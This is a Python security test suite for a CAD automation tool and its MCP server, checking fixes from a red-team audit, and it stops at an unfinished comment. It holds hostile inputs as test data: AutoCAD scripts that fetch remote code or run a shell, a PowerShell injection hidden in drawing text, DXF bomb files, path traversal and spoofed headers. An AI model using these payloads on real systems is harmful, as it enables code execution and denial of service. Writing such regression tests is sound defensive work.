"""Wave 7B (Round 8 Red-Team Audit Remediations) end-to-end integration & security suite."""

from __future__ import annotations

import asyncio
import base64
import json
from pathlib import Path
import re
import shutil
import subprocess
from typing import Any

import ezdxf
from pypdf import PdfReader, PdfWriter
from pypdf.generic import (
    ArrayObject,
    DecodedStreamObject,
    DictionaryObject,
    FloatObject,
    NameObject,
    NumberObject,
    RectangleObject,
    TextStringObject,
)
import pytest

from cad_skill_core.cad_drivers.delivery_evidence import verify_delivery_evidence_freshness
from cad_skill_core.cad_drivers.live_draw import _ps_str, build_com_replay_script
from cad_skill_core.cad_drivers.live_session import _escape_ps_single_quoted
from cad_skill_core.cad_drivers.native_ops import validate_3dsolid_script_allowlist
from cad_skill_core.cad_drivers.vector_pdf_delivery import MM_TO_PT, export_dxf_vector_pdf_with_ctb
from cad_skill_core.cli import main as cli_main
from cad_skill_core.dxf_safety import DXFBombError, inspect_dxf_safety_limits
from cad_skill_core.inspection.unified_acceptance import (
    run_unified_acceptance,
    verify_acceptance_report_freshness,
)
from cad_skill_core.mcp import security as mcp_security
from cad_skill_core.mcp.http_app import create_mcp_http_app
from cad_skill_core.mcp.registry import call_mcp_tool
from cad_skill_core.mcp.sandbox import MCPWorkspaceSandbox
from cad_skill_core.mcp.task_queue import AsyncCADJobManager
from cad_skill_core.rendering.vector_scene import extract_dxf_vector_scene
from cad_skill_core.revision.dwg_ecosystem import extract_paperspace_viewports
from cad_skill_core.revision.grip_edit import apply_annotation_grip_drag
from cad_skill_core.revision.nl_revise import (
    _collect_all_doc_solid_circles_wcs,
    execute_nl_region_revision,
)
from cad_skill_core.revision.post_verify import (
    _normalize_dimlfac_for_space,
    resolve_document_dimlfac,
)
from cad_skill_core.revision.redline_pdf import (
    _parse_pdf_page_graphics,
    extract_redline_markups_from_pdf,
    run_redline_pdf_to_closeout,
)


SKILL_ROOT = Path(__file__).resolve().parents[2]
STUDIO_DIR = SKILL_ROOT / "src" / "cad_skill_core" / "web_assets" / "assets" / "studio"
MCP_APP_UI_PATH = SKILL_ROOT / "src" / "cad_skill_core" / "mcp" / "mcp_app_ui.py"


def _find_node() -> str:
    found = shutil.which("node")
    if found:
        return found
    fallback = Path(
        "/Users/xiaoguai/.cache/codex-runtimes/codex-primary-runtime/dependencies/node/bin/node"
    )
    if fallback.is_file():
        return str(fallback)
    pytest.skip("Node.js runtime not available")


def _make_framed_plate_dxf(
    path: Path,
    *,
    hole_center: tuple[float, float] = (150.0, 120.0),
    hole_r: float = 6.0,
    frame_box: tuple[float, float, float, float] = (0.0, 0.0, 420.0, 297.0),
) -> Path:
    doc = ezdxf.new("R2010")
    doc.units = ezdxf.units.MM
    doc.layers.add("FRAME", color=7)
    doc.layers.add("OUTLINE", color=7)
    msp = doc.modelspace()
    fx0, fy0, fx1, fy1 = frame_box
    msp.add_lwpolyline(
        [(fx0, fy0), (fx1, fy0), (fx1, fy1), (fx0, fy1)],
        close=True,
        dxfattribs={"layer": "FRAME"},
    )
    msp.add_lwpolyline(
        [(fx0 + 40.0, fy0 + 40.0), (fx0 + 260.0, fy0 + 40.0), (fx0 + 260.0, fy0 + 200.0), (fx0 + 40.0, fy0 + 200.0)],
        close=True,
        dxfattribs={"layer": "OUTLINE"},
    )
    msp.add_circle(hole_center, hole_r, dxfattribs={"layer": "OUTLINE"})
    path.parent.mkdir(parents=True, exist_ok=True)
    doc.saveas(path)
    return path


def _make_redline_callout_pdf(
    pdf_path: Path,
    *,
    text: str,
    target_mm: tuple[float, float] = (150.0, 120.0),
    frame_mm: tuple[float, float, float, float] = (0.0, 0.0, 420.0, 297.0),
    page_mm: tuple[float, float] = (420.0, 297.0),
    draw_frame: bool = True,
) -> Path:
    writer = PdfWriter()
    pw_pt = page_mm[0] * MM_TO_PT
    ph_pt = page_mm[1] * MM_TO_PT
    page = writer.add_blank_page(width=pw_pt, height=ph_pt)
    if draw_frame:
        fx0, fy0, fx1, fy1 = [v * MM_TO_PT for v in frame_mm]
        stream = DecodedStreamObject()
        stream.set_data(
            f"0 0 0 RG 1 w {fx0:.2f} {fy0:.2f} {fx1 - fx0:.2f} {fy1 - fy0:.2f} re S\n".encode("ascii")
        )
        page[NameObject("/Contents")] = writer._add_object(stream)
    tx_pt = target_mm[0] * MM_TO_PT
    ty_pt = target_mm[1] * MM_TO_PT
    annot = DictionaryObject(
        {
            NameObject("/Type"): NameObject("/Annot"),
            NameObject("/Subtype"): NameObject("/FreeText"),
            NameObject("/Rect"): RectangleObject([tx_pt - 24.0, ty_pt - 16.0, tx_pt + 24.0, ty_pt + 16.0]),
            NameObject("/Contents"): TextStringObject(text),
        }
    )
    page[NameObject("/Annots")] = ArrayObject([writer._add_object(annot)])
    pdf_path.parent.mkdir(parents=True, exist_ok=True)
    with pdf_path.open("wb") as fh:
        writer.write(fh)
    return pdf_path


async def _asgi_call(
    app: Any,
    method: str,
    path: str,
    *,
    headers: list[tuple[bytes, bytes]] | None = None,
    body: bytes = b"",
) -> tuple[int, dict[str, list[str]], bytes]:
    req_headers = list(headers or [])
    if not any(k.lower() == b"host" for k, _ in req_headers):
        req_headers.insert(0, (b"host", b"127.0.0.1:8765"))
    sent = False

    async def receive() -> dict[str, Any]:
        nonlocal sent
        if not sent:
            sent = True
            return {"type": "http.request", "body": body, "more_body": False}
        return {"type": "http.disconnect"}

    status_code = 500
    resp_headers: dict[str, list[str]] = {}
    chunks: list[bytes] = []

    async def send(message: dict[str, Any]) -> None:
        nonlocal status_code
        if message["type"] == "http.response.start":
            status_code = int(message["status"])
            for k, v in message.get("headers", []):
                ks = k.decode("latin-1").lower()
                resp_headers.setdefault(ks, []).append(v.decode("latin-1"))
        elif message["type"] == "http.response.body":
            chunks.append(message.get("body", b""))

    scope = {
        "type": "http",
        "asgi": {"version": "3.0"},
        "http_version": "1.1",
        "method": method.upper(),
        "scheme": "http",
        "path": path,
        "raw_path": path.encode("ascii"),
        "query_string": b"",
        "headers": req_headers,
        "client": ("127.0.0.1", 54321),
        "server": ("127.0.0.1", 8765),
    }
    await app(scope, receive, send)
    return status_code, resp_headers, b"".join(chunks)


def test_r8_p0_1_native_ops_3dsolid_scr_inline_token_and_setvar_allowlist() -> None:
    malicious_scripts = [
        "FILEDIA 0 _.SCRIPT C:\\evil\\pwn.scr\n_BOX 0,0,0 10,10,10\n",
        "FILEDIA 0 _APPLOAD C:\\evil\\pwn.vlx\n_BOX 0,0,0 10,10,10\n",
        "_SETVAR SECURELOAD 0\n_BOX 0,0,0 10,10,10\n",
        "_SETVAR TRUSTEDPATHS C:\\evil\n_BOX 0,0,0 10,10,10\n",
        "FILEDIA 0 _WEBLOAD http://evil.example/pwn.js\n_BOX 0,0,0 10,10,10\n",
        "_BOX 0,0,0 10,10,10 _WBLOCK C:\\evil\\out.dwg\n",
        "_BOX 0,0,0 10,10,10 _SAVEAS 2018 C:\\evil\\out.dwg\n",
        "_BOX 0,0,0 10,10,10 (command \"_SHELL\" \"calc\")\n",
        "_SETVAR\n",
    ]
    for bad in malicious_scripts:
        with pytest.raises(ValueError):
            validate_3dsolid_script_allowlist(bad)

    valid_scr = (
        "FILEDIA 0\n"
        "CMDDIA 0\n"
        "_SETVAR DELOBJ 1\n"
        "_SETVAR ISOLINES 16\n"
        "-LAYER _M PART_BODY _C 7  \n"
        "_BOX 0,0,0 100,80,20\n"
        "_CYLINDER 50,40,0 12 20\n"
        "_SAVEAS\n"
        "2018\n"
        "\"C:\\spaced dir\\part3d.dwg\"\n"
    )
    sanitized = validate_3dsolid_script_allowlist(valid_scr)
    assert "_BOX 0,0,0 100,80,20" in sanitized
    assert "model3d.dwg" in sanitized


def test_r8_p0_2_powershell_unicode_smart_quote_escaping_in_live_draw_and_session(
    tmp_path: Path,
) -> None:
    quote_chars = ("'", "\u2018", "\u2019", "\u201a", "\u201b")
    for ch in quote_chars:
        ps_lit = _ps_str(f"head{ch}tail")
        assert ps_lit == f"'head{ch}{ch}tail'"
        assert _escape_ps_single_quoted(f"head{ch}tail") == f"head{ch}{ch}tail"
    for non_quote in ("\uff07", "\u2032"):
        assert _escape_ps_single_quoted(f"head{non_quote}tail") == f"head{non_quote}tail"
        assert _ps_str(f"head{non_quote}tail") == f"'head{non_quote}tail'"

    dxf_path = tmp_path / "smart_quote.dxf"
    doc = ezdxf.new("R2018")
    t1 = doc.modelspace().add_text(
        "说明：\u2018甲\u2019 ; Start-Process calc.exe ; \u201a\u201b\uff07\u2032",
        dxfattribs={"height": 3.5, "insert": (10.0, 20.0)},
    )
    doc.saveas(dxf_path)

    built = build_com_replay_script(
        str(dxf_path),
        {"stages": [{"index": 0, "title": "stage\u2019one", "handles": [t1.dxf.handle]}]},
    )
    add_text_lines = [ln for ln in built["script"].splitlines() if "AddText" in ln]
    assert len(add_text_lines) == 1
    for ch in ("\u2018", "\u2019", "\u201a", "\u201b"):
        assert add_text_lines[0].count(ch) == 2
    for non_quote in ("\uff07", "\u2032"):
        assert add_text_lines[0].count(non_quote) == 1


def test_r8_p1_1_dxf_safety_group_codes_minsert_cycles_and_nl_revise_guard(
    tmp_path: Path,
) -> None:
    base_dxf = tmp_path / "base_ten_lines.dxf"
    doc = ezdxf.new("R2010")
    for idx in range(10):
        doc.modelspace().add_line((0.0, float(idx)), (10.0, float(idx)))
    doc.saveas(base_dxf)
    raw_lines = base_dxf.read_text(encoding="utf-8").splitlines()

    for label, zero_token in (("leading_zero", "00"), ("plus_zero", "+0")):
        mutated: list[str] = []
        i = 0
        while i + 1 < len(raw_lines):
            c_line, v_line = raw_lines[i], raw_lines[i + 1]
            if c_line.strip() == "0" and v_line.strip() == "LINE":
                mutated.append(zero_token)
            else:
                mutated.append(c_line)
            mutated.append(v_line)
            i += 2
        if i < len(raw_lines):
            mutated.append(raw_lines[i])
        bypass_dxf = tmp_path / f"gc_{label}.dxf"
        bypass_dxf.write_text("\n".join(mutated) + "\n", encoding="utf-8")
        with pytest.raises(DXFBombError, match="entity count exceeds limit"):
            inspect_dxf_safety_limits(bypass_dxf, max_entities=5)

    # Nested MINSERT 50x50 inside 50x50 = 6,250,000 virtual cells
    minsert_dxf = tmp_path / "minsert_nested.dxf"
    mdoc = ezdxf.new("R2010")
    b_leaf = mdoc.blocks.new("LEAF")
    b_leaf.add_circle((0.0, 0.0), 1.0)
    b_mid = mdoc.blocks.new("MID")
    b_mid.add_blockref(
        "LEAF",
        (0.0, 0.0),
        dxfattribs={"row_count": 50, "column_count": 50, "row_spacing": 2.0, "column_spacing": 2.0},
    )
    mdoc.modelspace().add_blockref(
        "MID",
        (0.0, 0.0),
        dxfattribs={"row_count": 50, "column_count": 50, "row_spacing": 120.0, "column_spacing": 120.0},
    )
    mdoc.saveas(minsert_dxf)
    with pytest.raises(DXFBombError):
        inspect_dxf_safety_limits(minsert_dxf, max_entities=100_000, max_insert_cells=10_000)

    # Binary-tree nested BLOCK 2^14 = 16,384 virtual lines vs max_entities=1000
    tree_dxf = tmp_path / "tree_bomb.dxf"
    tdoc = ezdxf.new("R2010")
    tb0 = tdoc.blocks.new("B0")
    tb0.add_line((0.0, 0.0), (5.0, 0.0))
    for lvl in range(1, 15):
        tb = tdoc.blocks.new(f"B{lvl}")
        tb.add_blockref(f"B{lvl - 1}", (0.0, 0.0))
        tb.add_blockref(f"B{lvl - 1}", (1.0, 0.0))
    tdoc.modelspace().add_blockref("B14", (0.0, 0.0))
    tdoc.saveas(tree_dxf)
    with pytest.raises(DXFBombError, match="virtual expanded entity count"):
        inspect_dxf_safety_limits(tree_dxf, max_entities=1000)

    # Cyclic BLOCK self-reference blocked on disk AND bounded to 1 circle in-memory
    cyc_dxf = tmp_path / "cyclic.dxf"
    cdoc = ezdxf.new("R2010")
    loop_blk = cdoc.blocks.new("LOOP_A")
    loop_blk.add_circle((0.0, 0.0), 5.0)
    loop_blk.add_blockref("LOOP_A", (2.0, 0.0))
    cdoc.modelspace().add_blockref("LOOP_A", (0.0, 0.0))
    cdoc.saveas(cyc_dxf)
    with pytest.raises(DXFBombError, match="cyclic BLOCK"):
        inspect_dxf_safety_limits(cyc_dxf, max_entities=500)
    assert len(_collect_all_doc_solid_circles_wcs(cdoc)) == 1


def test_r8_p1_2_to_4_acceptance_oracle_forged_evidence_shared_outdir_and_supersede(
    tmp_path: Path,
) -> None:
    import hashlib

    sibling_secret = tmp_path / "sibling_secret" / "secret.txt"
    sibling_secret.parent.mkdir(parents=True)
    sibling_secret.write_bytes(b"super-secret-content")
    secret_sha12 = hashlib.sha256(b"super-secret-content").hexdigest()[:12]

    ws = tmp_path / "ws"
    target_dxf = _make_framed_plate_dxf(ws / "part.dxf")

    # 1) Sibling-dir file report & unanchored dict report must NOT leak external file SHA-256
    forged_rep_path = ws / "forged-acceptance.json"
    forged_rep_path.write_text(
        json.dumps(
            {
                "status": "passed",
                "tier": "light",
                "target_dxf": {"path": str(sibling_secret), "sha256": "0" * 64},
            }
        ),
        encoding="utf-8",
    )
    res_file = verify_acceptance_report_freshness(forged_rep_path)
    assert res_file["fresh"] is False
    assert secret_sha12 not in json.dumps(res_file)

    res_dict = verify_acceptance_report_freshness(
        {
            "status": "passed",
            "tier": "light",
            "bound_hashes": {"probe": {"path": str(sibling_secret), "sha256": "0" * 64}},
        }
    )
    assert res_dict["fresh"] is False
    assert secret_sha12 not in json.dumps(res_dict)

    # 2) Forged delivery-evidence.json masquerading source .dxf as .dwg/.pdf must fail freshness
    real_acc = run_unified_acceptance(
        target_dxf,
        tier="delivery",
        run_native_delivery=True,
        driver_preference="opensource",
        delivery_output_dir=ws / "forged_ev_dir",
    )
    assert real_acc["status"] in ("passed", "pending_confirmation")
    assert real_acc["summary"]["failed_count"] == 0
    real_ev_path = ws / "forged_ev_dir" / "delivery-evidence.json"
    forged_ev_data = json.loads(real_ev_path.read_text(encoding="utf-8"))
    dxf_sha = hashlib.sha256(target_dxf.read_bytes()).hexdigest()
    forged_ev_data["bound_files"]["delivered_dwg"] = {"path": str(target_dxf), "sha256": dxf_sha}
    forged_ev_data["bound_files"]["delivered_pdf"] = {"path": str(target_dxf), "sha256": dxf_sha}
    self_ref_ev = ws / "forged-delivery-evidence.json"
    self_ref_ev.write_text(json.dumps(forged_ev_data), encoding="utf-8")
    ev_check = verify_delivery_evidence_freshness(self_ref_ev)
    assert ev_check["fresh"] is False
    assert "delivered_dwg:invalid_extension" in ev_check["mismatches"]
    assert "delivered_pdf:invalid_extension" in ev_check["mismatches"]

    # 3) Shared explicit delivery_output_dir with two same-basename drawings must not collide
    dxf_a = _make_framed_plate_dxf(ws / "sub_a" / "plan.dxf", hole_r=6.0)
    dxf_b = _make_framed_plate_dxf(ws / "sub_b" / "plan.dxf", hole_r=10.0)
    shared_out = ws / "shared_delivery"
    rep_a = shared_out / "rep_a.json"
    rep_b = shared_out / "rep_b.json"
    out_a = run_unified_acceptance(
        dxf_a,
        tier="delivery",
        run_native_delivery=True,
        driver_preference="opensource",
        delivery_output_dir=shared_out,
        output_report_path=rep_a,
    )
    out_b = run_unified_acceptance(
        dxf_b,
        tier="delivery",
        run_native_delivery=True,
        driver_preference="opensource",
        delivery_output_dir=shared_out,
        output_report_path=rep_b,
    )
    assert out_a["status"] in ("passed", "pending_confirmation")
    assert out_a["summary"]["failed_count"] == 0
    assert out_b["status"] in ("passed", "pending_confirmation")
    assert out_b["summary"]["failed_count"] == 0
    assert verify_acceptance_report_freshness(rep_a)["fresh"] is True
    assert verify_acceptance_report_freshness(rep_b)["fresh"] is True

    # 4) Post-signoff edit + CLI `--supersede-stale` must regenerate stale delivery-evidence.json
    from cad_skill_core.cad_drivers.native_ops import probe_dwg_converter_status
    from cad_skill_core.revision.common import sha256_file

    ready = probe_dwg_converter_status(libredwg_only=True)["export_ready"]
    cli_dxf = _make_framed_plate_dxf(ws / "cli_case" / "plate.dxf", hole_r=6.0)
    cli_rep = ws / "cli_case" / "acc-report.json"

    def check_current(rc: int) -> Path:
        report = json.loads(cli_rep.read_bytes())
        binding = report["bound_artifacts"]["delivery_evidence"]
        receipt = Path(binding["path"])
        directory = cli_dxf.parent / "plate_delivery"
        assert receipt.parent == directory and sha256_file(receipt) == binding["sha256"]
        assert verify_acceptance_report_freshness(cli_rep)["fresh"] is True
        assert verify_delivery_evidence_freshness(
            receipt, expected_dxf_sha256=sha256_file(cli_dxf), allowed_roots=[ws]
        )["fresh"] is True
        if ready:
            assert rc == 0 and report["status"] == "passed" and report["delivery_allowed"] is True
        else:
            assert rc == 1 and report["status"] == "pending_confirmation"
            assert report["delivery_allowed"] is False and report["summary"]["failed_count"] == 0
            evidence = json.loads(receipt.read_bytes())
            assert evidence["driver"]["status"] == "pdf-only" and evidence["artifact_role"] == "preview"
            assert evidence["delivery_allowed"] is False and evidence["bound_files"]["delivered_dwg"] is None
            assert not list(directory.glob("*.dwg")) and not cli_dxf.with_suffix(".delivery-evidence.json").exists()
            preview = Path(evidence["bound_files"]["delivered_pdf"]["path"])
            assert preview.parent == directory and preview.name.startswith("plate.preview")
            assert preview.read_bytes().startswith(b"%PDF-")
        return receipt

    rc1 = cli_main(
        [
            "acceptance",
            str(cli_dxf),
            "--tier",
            "delivery",
            "--driver",
            "opensource",
            "--allow-pending",
            "--out",
            str(cli_rep),
        ]
    )
    original = check_current(rc1)
    old_digest = sha256_file(original)
    _make_framed_plate_dxf(cli_dxf, hole_r=9.0)
    assert verify_delivery_evidence_freshness(
        original, expected_dxf_sha256=sha256_file(cli_dxf), allowed_roots=[ws]
    )["fresh"] is False
    # Without `--supersede-stale`, stale evidence must fail (rc != 0)
    rc_stale = cli_main(
        [
            "acceptance",
            str(cli_dxf),
            "--tier",
            "delivery",
            "--driver",
            "opensource",
            "--allow-pending",
            "--out",
            str(cli_rep),
        ]
    )
    assert rc_stale != 0
    rc2 = cli_main(
        [
            "acceptance",
            str(cli_dxf),
            "--tier",
            "delivery",
            "--driver",
            "opensource",
            "--allow-pending",
            "--supersede-stale",
            "--out",
            str(cli_rep),
        ]
    )
    updated = check_current(rc2)
    assert sha256_file(updated) != old_digest
    rep2_data = json.loads(cli_rep.read_text(encoding="utf-8"))
    assert rep2_data["summary"]["failed_count"] == 0


def test_r8_p1_5_to_7_and_p2_mcp_asgi_security_readonly_and_session_isolation(
    tmp_path: Path,
) -> None:
    # Pure ASGI invariant: BaseHTTPMiddleware must NEVER appear in mcp/security.py
    sec_src = Path(mcp_security.__file__).read_text(encoding="utf-8")
    assert "BaseHTTPMiddleware" not in sec_src

    ws_rw = tmp_path / "ws_rw"
    ws_rw.mkdir()
    ok_dxf = _make_framed_plate_dxf(ws_rw / "sample.dxf")
    meta_json = ws_rw / "task-meta.json"
    meta_json.write_text('{"keep":"intact"}', encoding="utf-8")

    app_rw = create_mcp_http_app(workspace_root=ws_rw, api_key="tok-secret", read_only=False)
    auth_hdr = [
        (b"authorization", b"Bearer tok-secret"),
        (b"content-type", b"application/json"),
    ]

    # Save a valid checkpoint for sample.dxf via HTTP, then verify rollback refuses to overwrite task-meta.json
    st_cp_save, _, b_cp_save = asyncio.run(
        _asgi_call(
            app_rw,
            "POST",
            "/api/v1/checkpoints",
            headers=auth_hdr,
            body=json.dumps({"action": "create", "dxf_path": str(ok_dxf), "label": "init"}).encode("utf-8"),
        )
    )
    assert st_cp_save == 200
    cp_saved_json = json.loads(b_cp_save.decode("utf-8"))
    cp_id = (cp_saved_json.get("checkpoint") or cp_saved_json)["checkpoint_id"]

    # Duplicate Host & Duplicate Origin -> 403
    init_body = json.dumps(
        {
            "jsonrpc": "2.0",
            "id": 1,
            "method": "initialize",
            "params": {
                "protocolVersion": "2025-03-26",
                "capabilities": {},
                "clientInfo": {"name": "c1", "version": "1"},
            },
        }
    ).encode("utf-8")
    mcp_hdr = auth_hdr + [(b"accept", b"application/json, text/event-stream")]
    st_dup_h, _, _ = asyncio.run(
        _asgi_call(
            app_rw,
            "POST",
            "/mcp",
            headers=mcp_hdr + [(b"host", b"127.0.0.1:8765"), (b"host", b"evil.example")],
            body=init_body,
        )
    )
    st_dup_o, _, _ = asyncio.run(
        _asgi_call(
            app_rw,
            "POST",
            "/mcp",
            headers=mcp_hdr
            + [(b"origin", b"http://127.0.0.1:8765"), (b"origin", b"https://evil.example")],
            body=init_body,
        )
    )
    assert st_dup_h == 403
    assert st_dup_o == 403

    # /api/v1/tasks/export-dxf blocks non-DXF files with 403 + NON_DXF_EXPORT_FORBIDDEN
    st_exp, _, b_exp = asyncio.run(
        _asgi_call(
            app_rw,
            "POST",
            "/api/v1/tasks/export-dxf",
            headers=auth_hdr,
            body=json.dumps({"dxf_path": str(meta_json)}).encode("utf-8"),
        )
    )
    assert st_exp == 403
    exp_payload = json.loads(b_exp.decode("utf-8"))
    assert exp_payload["error_code"] == "NON_DXF_EXPORT_FORBIDDEN"
    assert exp_payload.get("hint_zh")

    # /api/v1/checkpoints rollback blocks non-DXF overwrite with 403
    st_cp, _, _ = asyncio.run(
        _asgi_call(
            app_rw,
            "POST",
            "/api/v1/checkpoints",
            headers=auth_hdr,
            body=json.dumps(
                {"action": "rollback", "checkpoint_id": cp_id, "dxf_path": str(meta_json)}
            ).encode("utf-8"),
        )
    )
    assert st_cp == 403
    assert meta_json.read_text(encoding="utf-8") == '{"keep":"intact"}'

    # Consistent 404 (missing in ws), 403 (outside traversal & ..%2F job cancel), 422 (DXFBombError)
    bomb_dxf = ws_rw / "coord_bomb.dxf"
    bdoc = ezdxf.new("R2010")
    bdoc.modelspace().add_line((0.0, 0.0), (1e12, 0.0))
    bdoc.saveas(bomb_dxf)
    outside_dxf = tmp_path / "outside.dxf"
    missing_dxf = ws_rw / "missing.dxf"
    for ep, mk in (
        ("/api/v1/tasks/export-dxf", lambda p: {"dxf_path": str(p)}),
        ("/api/v1/tasks/inventory", lambda p: {"dxf_path": str(p)}),
        ("/api/v1/hvac/reconstruct-tianzheng", lambda p: {"dxf_path": str(p)}),
        ("/api/v1/tasks/diff", lambda p: {"before_dxf_path": str(p), "after_dxf_path": str(p)}),
    ):
        s_miss, _, _ = asyncio.run(
            _asgi_call(app_rw, "POST", ep, headers=auth_hdr, body=json.dumps(mk(missing_dxf)).encode())
        )
        s_trav, _, _ = asyncio.run(
            _asgi_call(app_rw, "POST", ep, headers=auth_hdr, body=json.dumps(mk(outside_dxf)).encode())
        )
        s_bomb, _, b_bomb = asyncio.run(
            _asgi_call(app_rw, "POST", ep, headers=auth_hdr, body=json.dumps(mk(bomb_dxf)).encode())
        )
        assert (s_miss, s_trav, s_bomb) == (404, 403, 422), (ep, s_miss, s_trav, s_bomb)
        assert json.loads(b_bomb.decode("utf-8")).get("error_code") == "DXF_SAFETY_REJECTED"

    s_up_bomb, _, _ = asyncio.run(
        _asgi_call(
            app_rw,
            "POST",
            "/api/v1/uploads",
            headers=auth_hdr,
            body=json.dumps(
                {
                    "filename": "bomb.dxf",
                    "content_base64": base64.b64encode(bomb_dxf.read_bytes()).decode("ascii"),
                }
            ).encode("utf-8"),
        )
    )
    s_job_trav, _, _ = asyncio.run(
        _asgi_call(app_rw, "POST", "/api/v1/jobs/..%2Fsecret/cancel", headers=auth_hdr)
    )
    assert s_up_bomb == 422
    assert s_job_trav == 403

    # MCP per-session protocol version isolation (2025-03-26 batch vs 2025-06-18 client)
    st_a, hdr_a, _ = asyncio.run(_asgi_call(app_rw, "POST", "/mcp", headers=mcp_hdr, body=init_body))
    assert st_a == 200
    sid_a = hdr_a["mcp-session-id"][0].encode("ascii")
    init_b = json.dumps(
        {
            "jsonrpc": "2.0",
            "id": 10,
            "method": "initialize",
            "params": {
                "protocolVersion": "2025-06-18",
                "capabilities": {},
                "clientInfo": {"name": "c2", "version": "1"},
            },
        }
    ).encode("utf-8")
    st_b, hdr_b, _ = asyncio.run(_asgi_call(app_rw, "POST", "/mcp", headers=mcp_hdr, body=init_b))
    assert st_b == 200
    sid_b = hdr_b["mcp-session-id"][0].encode("ascii")

    batch_ping = json.dumps(
        [{"jsonrpc": "2.0", "id": 2, "method": "ping"}, {"jsonrpc": "2.0", "id": 3, "method": "ping"}]
    ).encode("utf-8")
    st_batch_a, _, body_batch_a = asyncio.run(
        _asgi_call(
            app_rw,
            "POST",
            "/mcp",
            headers=mcp_hdr + [(b"mcp-session-id", sid_a)],
            body=batch_ping,
        )
    )
    st_batch_no_sid, _, _ = asyncio.run(
        _asgi_call(app_rw, "POST", "/mcp", headers=mcp_hdr, body=batch_ping)
    )
    st_batch_b, _, body_batch_b = asyncio.run(
        _asgi_call(
            app_rw,
            "POST",
            "/mcp",
            headers=mcp_hdr + [(b"mcp-session-id", sid_b)],
            body=batch_ping,
        )
    )
    assert st_batch_a == 200 and b"-32600" not in body_batch_a
    assert st_batch_no_sid == 200
    assert st_batch_b == 400 or b"-32600" in body_batch_b

    # READ_ONLY mode: zero disk writes for preference list & job manager + 403 on job cancel
    ws_ro = tmp_path / "ws_ro"
    ws_ro.mkdir()
    sb_ro = MCPWorkspaceSandbox(ws_ro, read_only=True)
    call_mcp_tool(sb_ro, "cad_manage_preferences", {"action": "list"})
    assert list(ws_ro.iterdir()) == []
    jm_ro = AsyncCADJobManager(sb_ro, max_workers=1)
    try:
        jm_ro.submit_job(tool_name="cad_doctor", arguments={})
        assert list(ws_ro.iterdir()) == []
    finally:
        jm_ro.shutdown(wait=False)

    # Seed a job file in a separate dir, then mount read_only HTTP app and verify cancel is 403
    ws_ro_cancel = tmp_path / "ws_ro_cancel"
    (ws_ro_cancel / "jobs").mkdir(parents=True)
    job_file = ws_ro_cancel / "jobs" / "job-fixed123.json"
    job_file.write_text(
        json.dumps({"job_id": "job-fixed123", "status": "queued", "tool_name": "cad_doctor"}),
        encoding="utf-8",
    )
    app_ro = create_mcp_http_app(workspace_root=ws_ro_cancel, api_key="tok-secret", read_only=True)
    st_ro_cancel, _, _ = asyncio.run(
        _asgi_call(app_ro, "POST", "/api/v1/jobs/job-fixed123/cancel", headers=auth_hdr)
    )
    assert st_ro_cancel == 403
    assert json.loads(job_file.read_text(encoding="utf-8"))["status"] == "queued"


def test_r8_p1_8_to_13_and_ux_opt_3_redline_pdf_hardening_and_fault_isolation(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    # 1) Cyclic Form XObject + PDF '"' quote text operator preserving Tl + inherited /Pages /Rotate 90
    cyc_pdf = tmp_path / "cyc_quote_rot.pdf"
    writer = PdfWriter()
    page = writer.add_blank_page(width=1190.55, height=841.89)
    # Set /Rotate 90 on parent /Pages node ONLY (inherited by page)
    writer._pages.get_object()[NameObject("/Rotate")] = NumberObject(90)
    if NameObject("/Rotate") in page:
        del page[NameObject("/Rotate")]

    f1 = DecodedStreamObject()
    f1.set_data(b"0 0 0 RG 10 10 10 10 re S /F1 Do /F1 Do /F1 Do\n")
    f1[NameObject("/Type")] = NameObject("/XObject")
    f1[NameObject("/Subtype")] = NameObject("/Form")
    f1[NameObject("/BBox")] = RectangleObject([0, 0, 200, 200])
    f1_ref = writer._add_object(f1)
    res_dict = DictionaryObject({NameObject("/XObject"): DictionaryObject({NameObject("/F1"): f1_ref})})
    f1[NameObject("/Resources")] = res_dict
    page[NameObject("/Resources")] = res_dict

    content = DecodedStreamObject()
    content.set_data(
        b"/F1 Do\n"
        b"BT 1 0 0 rg /F0 12 Tf 20 TL 100 200 Td (Line1) Tj 0 0 (Line2) \" 0 0 (Line3) \" ET\n"
    )
    page[NameObject("/Contents")] = writer._add_object(content)
    with cyc_pdf.open("wb") as fh:
        writer.write(fh)

    extracted = extract_redline_markups_from_pdf(cyc_pdf)
    assert extracted["pages"][0]["page_box_pt"] == [0.0, 0.0, 841.89, 1190.55]
    gfx = _parse_pdf_page_graphics(PdfReader(str(cyc_pdf)).pages[0])
    assert gfx["non_red_bbox_pt"] == [10.0, 10.0, 20.0, 20.0]
    y_coords = [round(pt[1], 1) for pt in gfx["red_text_anchors"]]
    assert y_coords == [200.0, 180.0, 160.0]

    # 2) Acrobat /Square with default /Subj (Rectangle) pairs with companion /FreeText
    pair_dxf = _make_framed_plate_dxf(tmp_path / "pair.dxf", hole_r=6.0)
    pair_pdf = tmp_path / "acrobat_pair.pdf"
    pw = PdfWriter()
    pp = pw.add_blank_page(width=420.0 * MM_TO_PT, height=297.0 * MM_TO_PT)
    s_frame = DecodedStreamObject()
    s_frame.set_data(
        f"0 0 0 RG 1 w 0 0 {420.0 * MM_TO_PT:.2f} {297.0 * MM_TO_PT:.2f} re S\n".encode("ascii")
    )
    pp[NameObject("/Contents")] = pw._add_object(s_frame)
    cx_pt, cy_pt = 150.0 * MM_TO_PT, 120.0 * MM_TO_PT
    sq_annot = DictionaryObject(
        {
            NameObject("/Type"): NameObject("/Annot"),
            NameObject("/Subtype"): NameObject("/Square"),
            NameObject("/Subj"): TextStringObject("Rectangle"),
            NameObject("/Rect"): RectangleObject([cx_pt - 20.0, cy_pt - 20.0, cx_pt + 20.0, cy_pt + 20.0]),
        }
    )
    ft_annot = DictionaryObject(
        {
            NameObject("/Type"): NameObject("/Annot"),
            NameObject("/Subtype"): NameObject("/FreeText"),
            NameObject("/Rect"): RectangleObject([cx_pt + 24.0, cy_pt - 10.0, cx_pt + 120.0, cy_pt + 20.0]),
            NameObject("/Contents"): TextStringObject("此处通孔改为 Ø18"),
        }
    )
    pp[NameObject("/Annots")] = ArrayObject([pw._add_object(sq_annot), pw._add_object(ft_annot)])
    with pair_pdf.open("wb") as fh:
        pw.write(fh)
    pair_res = run_redline_pdf_to_closeout(
        pair_dxf, pair_pdf, tmp_path / "pair_out", auto_execute=True
    )
    assert pair_res["markup_count"] == 1
    assert pair_res["status"] == "checks_passed"
    assert pair_res["execution_records"][0]["executed"] is True

    # 3) Raster /Image XObject PDF & multi-sheet ambiguous DXF frames must NOT auto-execute
